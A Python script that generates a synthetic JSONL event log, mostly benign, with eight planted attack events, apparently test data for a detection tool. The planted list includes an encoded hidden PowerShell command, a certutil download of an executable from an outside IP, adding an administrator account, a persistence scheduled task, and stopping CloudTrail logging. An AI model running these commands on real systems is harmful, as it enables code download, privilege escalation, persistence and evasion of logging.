"""Write a seeded JSONL log of mostly benign events with a few planted attacks.

    python examples/make_events.py examples/events.jsonl
"""
import json
import random
import sys

rng = random.Random(7)
SYS = "C:\\Windows\\System32\\"


def proc(image, cmd, parent=SYS + "..\\explorer.exe"):
    return {"Image": image, "CommandLine": cmd, "ParentImage": parent}


BENIGN = [
    lambda: proc(SYS + "WindowsPowerShell\\v1.0\\powershell.exe", f"powershell -File C:\\scripts\\job{rng.randint(1, 9)}.ps1"),
    lambda: proc(SYS + "certutil.exe", "certutil -hashfile C:\\tools\\setup.msi SHA256"),
    lambda: proc(SYS + "net.exe", "net localgroup administrators"),
    lambda: proc(SYS + "schtasks.exe", "schtasks /query /fo LIST"),
    lambda: proc(SYS + "cmd.exe", "cmd /c dir"),
    lambda: {"program": "sshd", "src_ip": f"10.20.{rng.randint(0, 9)}.{rng.randint(2, 250)}",
             "message": "Accepted publickey for root from 10.20.1.5 port 40022 ssh2"},
    lambda: {"program": "sshd", "src_ip": "198.51.100.40",
             "message": "Accepted password for deploy from 198.51.100.40 port 5050 ssh2"},
    lambda: {"eventSource": "signin.amazonaws.com", "eventName": "ConsoleLogin",
             "userIdentity": {"type": "IAMUser"}, "additionalEventData": {"MFAUsed": "Yes"},
             "responseElements": {"ConsoleLogin": "Success"}},
    lambda: {"eventSource": "cloudtrail.amazonaws.com", "eventName": "GetTrailStatus"},
]

ATTACKS = [
    proc(SYS + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"),
    proc(SYS + "certutil.exe", "certutil -urlcache -split -f http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe"),
    proc(SYS + "cmd.exe", "cmd /c whoami", parent=SYS + "inetsrv\\w3wp.exe"),
    proc(SYS + "net.exe", "net localgroup administrators svc_tmp /add"),
    proc(SYS + "schtasks.exe", "schtasks /create /sc onlogon /tn u /tr C:\\Users\\Public\\u.hta"),
    {"program": "sshd", "src_ip": "198.51.100.23", "message": "Accepted password for root from 198.51.100.23 port 1 ssh2"},
    {"eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging"},
    {"eventSource": "signin.amazonaws.com", "eventName": "ConsoleLogin", "userIdentity": {"type": "IAMUser"},
     "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}},
]


def main(out: str, n: int = 2000) -> None:
    events = [rng.choice(BENIGN)() for _ in range(n - len(ATTACKS))]
    for a in ATTACKS:
        events.insert(rng.randrange(len(events)), a)
    with open(out, "w", encoding="utf-8") as fh:
        for e in events:
            fh.write(json.dumps(e) + "\n")
    print(f"wrote {len(events)} events ({len(ATTACKS)} planted) to {out}")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "examples/events.jsonl")
